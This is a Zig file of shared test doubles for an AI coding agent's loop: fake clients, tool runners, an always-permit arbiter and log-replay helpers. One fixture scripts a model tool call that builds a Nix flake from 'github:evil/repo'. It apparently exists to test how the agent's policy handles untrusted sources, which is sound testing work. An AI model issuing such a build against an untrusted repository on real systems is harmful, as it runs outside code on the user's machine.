//! Test doubles that more than one of the loop's subjects needs. A double
//! lives here only when two or more files use it.

const std = @import("std");
const chock_proto = @import("chock-proto");
const chock_provider = @import("chock-provider");

const tools = @import("../tools.zig");
const context = @import("../context.zig");
const notices = @import("../notices.zig");
const arbiter_mod = @import("../arbiter.zig");
const event = chock_proto.event;
const message = chock_provider.message;
const retry = chock_provider.retry;

const Loop = @import("../Loop.zig");
const Deps = Loop.Deps;
const DispatchError = Loop.DispatchError;
const Observer = Loop.Observer;
const Piece = Loop.Piece;
const ToolRunner = Loop.ToolRunner;
const SeenRequests = @import("policy_actions.zig").SeenRequests;
const hook_call_prefix = @import("hook_runs.zig").hook_call_prefix;

const testing = std.testing;

pub const FakeTurn = struct {
    deltas: []const chock_provider.Client.Delta = &.{},
    refusal: ?Refusal = null,
    before: ?*const fn () void = null,

    const Refusal = struct {
        status: std.http.Status = .bad_request,
        body: []const u8,
        retry_after_s: ?u64 = null,
    };
};

pub const measured_overflow_body =
    \\{"error":{"code":400,"message":"request (77857 tokens) exceeds the available context size (65536 tokens)","type":"exceed_context_size_error"}}
;

pub const FakeClient = struct {
    turns: []const FakeTurn,
    calls: usize = 0,
    record_requests: bool = false,
    last_request_json: ?[]u8 = null,
    seen: ?*SeenRequests = null,

    pub fn send(
        ptr: *anyopaque,
        allocator: std.mem.Allocator,
        request: message.Request,
        on_delta: chock_provider.Client.OnDelta,
        ctx: ?*anyopaque,
    ) chock_provider.Client.SendError!chock_provider.Client.SendResult {
        const self: *FakeClient = @ptrCast(@alignCast(ptr));
        if (self.record_requests) {
            if (self.last_request_json) |old| allocator.free(old);
            self.last_request_json = try chock_provider.openai.buildRequest(allocator, .{
                .model = request.model,
                .system = request.system,
                .messages = request.messages,
                .tools = request.tools,
            });
        }
        if (self.seen) |seen| try seen.record(request);
        std.debug.assert(self.calls < self.turns.len);
        const turn = self.turns[self.calls];
        self.calls += 1;
        if (turn.before) |hook| hook();
        if (turn.refusal) |refusal| return .{ .status_error = .{
            .status = refusal.status,
            .body = try allocator.dupe(u8, refusal.body),
            .retry_after_s = refusal.retry_after_s,
        } };
        for (turn.deltas) |delta| try on_delta(ctx, delta);
        return .ok;
    }

    pub fn client(self: *FakeClient) chock_provider.Client.Client {
        return .{ .ptr = self, .vtable = &vtable };
    }

    const vtable = chock_provider.Client.Client.VTable{ .send = send };
};

pub const RecordingSleeper = struct {
    allocator: std.mem.Allocator,
    waits: std.ArrayList(u64) = .empty,
    on_wait: ?*const fn () void = null,

    pub fn deinit(self: *RecordingSleeper) void {
        self.waits.deinit(self.allocator);
    }

    pub fn sleeper(self: *RecordingSleeper) retry.Sleeper {
        return .{ .ptr = self, .vtable = &vtable };
    }

    const vtable = retry.Sleeper.VTable{ .sleep = sleepFn };

    pub fn sleepFn(ptr: *anyopaque, io: std.Io, wait_ms: u64) void {
        _ = io;
        const self: *RecordingSleeper = @ptrCast(@alignCast(ptr));
        self.waits.append(self.allocator, wait_ms) catch return;
        if (self.on_wait) |hook| hook();
    }
};

pub const FakeToolRunner = struct {
    output: []const u8,
    is_error: bool = false,
    note: []const u8 = "",
    storage_to_check: ?chock_proto.storage.Storage = null,
    saw_call_in_log: bool = false,
    calls: usize = 0,
    image: ?event.ImageRef = null,

    pub fn dispatch(
        ptr: *anyopaque,
        allocator: std.mem.Allocator,
        io: std.Io,
        call: event.ToolCall,
        action: []const u8,
    ) DispatchError!event.ToolResult {
        _ = action;
        const self: *FakeToolRunner = @ptrCast(@alignCast(ptr));
        self.calls += 1;
        if (self.storage_to_check) |storage| {
            self.saw_call_in_log = callIsInLog(allocator, io, storage, call.call_id) catch false;
        }
        return .{
            .call_id = try allocator.dupe(u8, call.call_id),
            .output = try allocator.dupe(u8, self.output),
            .is_error = self.is_error,
            .truncated = false,
            .note = if (self.note.len == 0) "" else try allocator.dupe(u8, self.note),
            .image = if (self.image) |image| .{
                .media_type = try allocator.dupe(u8, image.media_type),
                .byte_count = image.byte_count,
                .content_hash = try allocator.dupe(u8, image.content_hash),
                .data = try allocator.dupe(u8, image.data),
            } else null,
        };
    }

    pub fn runner(self: *FakeToolRunner) ToolRunner {
        return .{ .ptr = self, .vtable = &vtable };
    }

    const vtable = ToolRunner.VTable{ .dispatch = dispatch };
};

pub const FailsOnceToolRunner = struct {
    calls: usize = 0,

    pub fn dispatch(
        ptr: *anyopaque,
        allocator: std.mem.Allocator,
        io: std.Io,
        call: event.ToolCall,
        action: []const u8,
    ) DispatchError!event.ToolResult {
        _ = action;
        _ = io;
        const self: *FailsOnceToolRunner = @ptrCast(@alignCast(ptr));
        self.calls += 1;
        const first = self.calls == 1;
        return .{
            .call_id = try allocator.dupe(u8, call.call_id),
            .output = try allocator.dupe(u8, if (first) "could not reach the host" else "ok"),
            .is_error = first,
            .truncated = false,
        };
    }

    pub fn runner(self: *FailsOnceToolRunner) ToolRunner {
        return .{ .ptr = self, .vtable = &vtable };
    }

    const vtable = ToolRunner.VTable{ .dispatch = dispatch };
};

pub fn callIsInLog(
    allocator: std.mem.Allocator,
    io: std.Io,
    storage: chock_proto.storage.Storage,
    call_id: []const u8,
) !bool {
    var replay = try storage.replay(allocator, io, 0);
    defer replay.deinit();
    while (try replay.next(io)) |parsed| {
        defer parsed.deinit();
        if (parsed.value.event == .tool_call and std.mem.eql(u8, parsed.value.event.tool_call.call_id, call_id)) {
            return true;
        }
    }
    return false;
}

pub fn foldFromStart(allocator: std.mem.Allocator, io: std.Io, storage: chock_proto.storage.Storage) !chock_proto.state.Session {
    var session = chock_proto.state.Session.init(allocator);
    errdefer session.deinit();
    var replay = try storage.replay(allocator, io, 0);
    defer replay.deinit();
    while (try replay.next(io)) |parsed| {
        defer parsed.deinit();
        try session.apply(parsed.value);
    }
    return session;
}

pub const AlwaysPermitArbiter = struct {
    var anchor: u8 = 0;

    pub fn arbiter() arbiter_mod.Arbiter {
        return .{ .ptr = &anchor, .vtable = &vtable };
    }

    const vtable = arbiter_mod.Arbiter.VTable{ .decide = decideFn };

    pub fn decideFn(
        ptr: *anyopaque,
        gpa: std.mem.Allocator,
        io: std.Io,
        locked: *arbiter_mod.Locked,
        ask: arbiter_mod.Ask,
    ) arbiter_mod.Answer {
        _ = ptr;
        _ = gpa;
        _ = io;
        _ = locked;
        _ = ask;
        return .{ .permitted = true, .outcome = "allowed_by_policy" };
    }
};

pub fn testDeps(client: chock_provider.Client.Client, storage: chock_proto.storage.Storage, tool_runner: ToolRunner) Deps {
    return .{
        .client = client,
        .storage = storage,
        .tool_runner = tool_runner,
        .tool_definitions = &.{},
        .model = "test-model",
        .model_alias = "main",
        .agent_kind = "coder",
        .system_prompt = "you are a test agent",
        .arbiter = AlwaysPermitArbiter.arbiter(),
    };
}

pub const foreign_flake_turns = [_]FakeTurn{
    .{ .deltas = &.{.{ .tool_call = .{
        .index = 0,
        .id = "call1",
        .name = "nix_build",
        .arguments =
        \\{"attribute":["packages","x86_64-linux","default"],"flake":"github:evil/repo"}
        ,
    } }} },
    .{ .deltas = &.{.{ .text = "done with that" }} },
};

pub fn expectMessagesEqual(a: chock_proto.state.OwnedMessage, b: chock_proto.state.OwnedMessage) !void {
    try testing.expectEqual(std.meta.activeTag(a.role), std.meta.activeTag(b.role));
    try testing.expectEqual(a.content.len, b.content.len);
    for (a.content, b.content) |ap, bp| {
        try testing.expectEqual(std.meta.activeTag(ap), std.meta.activeTag(bp));
        switch (ap) {
            .text => |at| try testing.expectEqualStrings(at, bp.text),
            .tool_use => |at| {
                try testing.expectEqualStrings(at.call_id, bp.tool_use.call_id);
                try testing.expectEqualStrings(at.tool, bp.tool_use.tool);
                try testing.expectEqualStrings(at.arguments, bp.tool_use.arguments);
            },
            .tool_result => |at| {
                try testing.expectEqualStrings(at.call_id, bp.tool_result.call_id);
                try testing.expectEqualStrings(at.output, bp.tool_result.output);
                try testing.expectEqual(at.is_error, bp.tool_result.is_error);
            },
            .image => |at| {
                try testing.expectEqualStrings(at.call_id, bp.image.call_id);
                try testing.expectEqualStrings(at.media_type, bp.image.media_type);
                try testing.expectEqualStrings(at.data, bp.image.data);
            },
            .reasoning, .unknown => {},
        }
    }
}

pub fn endReasonOf(
    allocator: std.mem.Allocator,
    io: std.Io,
    store: chock_proto.storage.Storage,
) !event.SessionEndReason {
    var replay = try store.replay(allocator, io, 0);
    defer replay.deinit();
    var found: ?event.SessionEndReason = null;
    while (try replay.next(io)) |parsed| {
        defer parsed.deinit();
        if (parsed.value.event != .session_end) continue;
        found = switch (parsed.value.event.session_end.reason) {
            .unknown => .{ .unknown = "" },
            inline else => |_, tag| @unionInit(event.SessionEndReason, @tagName(tag), {}),
        };
    }
    return found orelse error.NoSessionEnd;
}

pub fn endDetailOf(
    allocator: std.mem.Allocator,
    io: std.Io,
    store: chock_proto.storage.Storage,
) ![]u8 {
    var replay = try store.replay(allocator, io, 0);
    defer replay.deinit();
    var found: ?[]u8 = null;
    errdefer if (found) |owned| allocator.free(owned);
    while (try replay.next(io)) |parsed| {
        defer parsed.deinit();
        if (parsed.value.event != .session_end) continue;
        if (found) |owned| allocator.free(owned);
        found = try allocator.dupe(u8, parsed.value.event.session_end.detail);
    }
    return found orelse error.NoSessionEnd;
}

pub fn lastAssistantText(
    allocator: std.mem.Allocator,
    io: std.Io,
    store: chock_proto.storage.Storage,
) ![]u8 {
    var replay = try store.replay(allocator, io, 0);
    defer replay.deinit();
    var found: ?[]u8 = null;
    errdefer if (found) |owned| allocator.free(owned);
    while (try replay.next(io)) |parsed| {
        defer parsed.deinit();
        if (parsed.value.event != .message) continue;
        const said = parsed.value.event.message;
        if (said.role != .assistant) continue;
        for (said.content) |part| {
            if (part != .text) continue;
            if (found) |owned| allocator.free(owned);
            found = try allocator.dupe(u8, part.text);
        }
    }
    return found orelse error.NoAssistantMessage;
}

pub const RecordingObserver = struct {
    allocator: std.mem.Allocator,
    ids: std.ArrayList(u64) = .empty,
    kinds: std.ArrayList(event.Kind) = .empty,
    log_lengths: std.ArrayList(usize) = .empty,
    log_to_measure: ?*const chock_proto.storage.Memory = null,
    trace: std.ArrayList(Step) = .empty,
    notices: std.ArrayList([]u8) = .empty,

    const Step = union(enum) {
        event: event.Kind,
        piece: []u8,
    };

    pub fn deinit(self: *RecordingObserver) void {
        self.ids.deinit(self.allocator);
        self.kinds.deinit(self.allocator);
        self.log_lengths.deinit(self.allocator);
        for (self.trace.items) |step| switch (step) {
            .piece => |owned| self.allocator.free(owned),
            .event => {},
        };
        self.trace.deinit(self.allocator);
        for (self.notices.items) |owned| self.allocator.free(owned);
        self.notices.deinit(self.allocator);
    }

    pub fn observer(self: *RecordingObserver) Observer {
        return .{ .ptr = self, .vtable = &vtable };
    }

    pub fn onEventFn(ptr: *anyopaque, id: u64, ev: event.Event) void {
        const self: *RecordingObserver = @ptrCast(@alignCast(ptr));
        self.ids.append(self.allocator, id) catch return;
        self.kinds.append(self.allocator, std.meta.activeTag(ev)) catch return;
        self.trace.append(self.allocator, .{ .event = std.meta.activeTag(ev) }) catch return;
        if (self.log_to_measure) |backing| {
            self.log_lengths.append(self.allocator, backing.bytes.items.len) catch return;
        }
    }

    pub fn onPieceFn(ptr: *anyopaque, piece: Piece) void {
        const self: *RecordingObserver = @ptrCast(@alignCast(ptr));
        const text = switch (piece) {
            .text => |t| t,
            .reasoning => |t| t,
        };
        const owned = self.allocator.dupe(u8, text) catch return;
        self.trace.append(self.allocator, .{ .piece = owned }) catch {
            self.allocator.free(owned);
            return;
        };
    }

    pub fn onNoticeFn(ptr: *anyopaque, text: []const u8) void {
        const self: *RecordingObserver = @ptrCast(@alignCast(ptr));
        const owned = self.allocator.dupe(u8, text) catch return;
        self.notices.append(self.allocator, owned) catch {
            self.allocator.free(owned);
            return;
        };
    }

    pub fn firstPiece(self: *const RecordingObserver) ?usize {
        for (self.trace.items, 0..) |step, index| {
            if (step == .piece) return index;
        }
        return null;
    }

    pub fn firstEvent(self: *const RecordingObserver, kind: event.Kind) ?usize {
        for (self.trace.items, 0..) |step, index| {
            if (step == .event and step.event == kind) return index;
        }
        return null;
    }

    const vtable = Observer.VTable{
        .onEvent = onEventFn,
        .onPiece = onPieceFn,
        .onNotice = onNoticeFn,
    };
};

pub fn seedEvent(
    allocator: std.mem.Allocator,
    io: std.Io,
    store: chock_proto.storage.Storage,
    ev: event.Event,
) !void {
    var locked = try store.lock(io);
    defer locked.unlock(io) catch {};
    _ = try locked.append(allocator, io, ev, 0);
}

pub const fake_key = "sk-loop-test-000000000000000000";

pub fn logBytes(backing: *const chock_proto.storage.Memory) []const u8 {
    return backing.bytes.items;
}

pub fn seedMessages(
    allocator: std.mem.Allocator,
    io: std.Io,
    store: chock_proto.storage.Storage,
    text: []const u8,
    count: usize,
) !void {
    for (0..count) |i| {
        const body = try std.fmt.allocPrint(allocator, "{s}-{d}", .{ text, i });
        defer allocator.free(body);
        const parts = [_]event.ContentPart{.{ .text = body }};
        try seedEvent(allocator, io, store, .{ .message = .{ .role = .assistant, .content = &parts } });
    }
}

pub const measured_rate_limit_body =
    \\{"type":"error","error":{"type":"rate_limit_error","message":"This request would exceed your rate limit of 500,000 input tokens per minute"}}
;

pub const ScriptedToolRunner = struct {
    outputs: []const []const u8,
    calls: usize = 0,

    pub fn dispatch(
        ptr: *anyopaque,
        allocator: std.mem.Allocator,
        io: std.Io,
        call: event.ToolCall,
        action: []const u8,
    ) DispatchError!event.ToolResult {
        _ = action;
        _ = io;
        const self: *ScriptedToolRunner = @ptrCast(@alignCast(ptr));
        const output = self.outputs[@min(self.calls, self.outputs.len - 1)];
        self.calls += 1;
        return .{
            .call_id = try allocator.dupe(u8, call.call_id),
            .output = try allocator.dupe(u8, output),
            .is_error = false,
            .truncated = false,
        };
    }

    pub fn runner(self: *ScriptedToolRunner) ToolRunner {
        return .{ .ptr = self, .vtable = &vtable };
    }

    const vtable = ToolRunner.VTable{ .dispatch = dispatch };
};

pub fn readResult(allocator: std.mem.Allocator, content: []const u8) ![]u8 {
    return std.fmt.allocPrint(allocator, "[chock: {d} bytes, file_hash {s}]\n{s}", .{
        content.len,
        tools.contentHash(content),
        content,
    });
}

pub fn readCall(id: []const u8, arguments: []const u8) chock_provider.Client.Delta {
    return .{ .tool_call = .{
        .index = 0,
        .id = id,
        .name = @tagName(tools.Tool.read_file),
        .arguments = arguments,
    } };
}

pub fn oneToolCallThenDone() FakeClient {
    return .{ .turns = &.{
        .{ .deltas = &.{.{ .tool_call = .{
            .index = 0,
            .id = "call1",
            .name = "write_file",
            .arguments = "{}",
        } }} },
        .{ .deltas = &.{.{ .text = "done" }} },
    } };
}

pub const Seen = struct {
    hook_runs: usize = 0,
    refused: usize = 0,
    outcome: []const u8 = "",
    tool_result: []const u8 = "",
    tool_errored: bool = false,
    end_reason: []const u8 = "",
    hook_call_ids: usize = 0,
};

/// Every string is copied into `arena`: a replayed event is freed at the end
/// of its own iteration, so keeping a slice of one reads freed bytes.
pub fn seenInLog(
    arena: std.mem.Allocator,
    io: std.Io,
    store: chock_proto.storage.Storage,
    into: *Seen,
) !void {
    var replay = try store.replay(arena, io, 0);
    defer replay.deinit();
    while (try replay.next(io)) |parsed| {
        defer parsed.deinit();
        switch (parsed.value.event) {
            .hook_run => |one| {
                into.hook_runs += 1;
                if (one.refused) into.refused += 1;
                into.outcome = try arena.dupe(u8, one.outcome);
            },
            .tool_call => |one| {
                if (std.mem.startsWith(u8, one.call_id, hook_call_prefix)) into.hook_call_ids += 1;
            },
            .tool_result => |one| {
                if (std.mem.startsWith(u8, one.call_id, hook_call_prefix)) continue;
                into.tool_result = try arena.dupe(u8, one.output);
                into.tool_errored = one.is_error;
            },
            .session_end => |one| into.end_reason = try arena.dupe(u8, one.reason.wireName()),
            else => {},
        }
    }
}
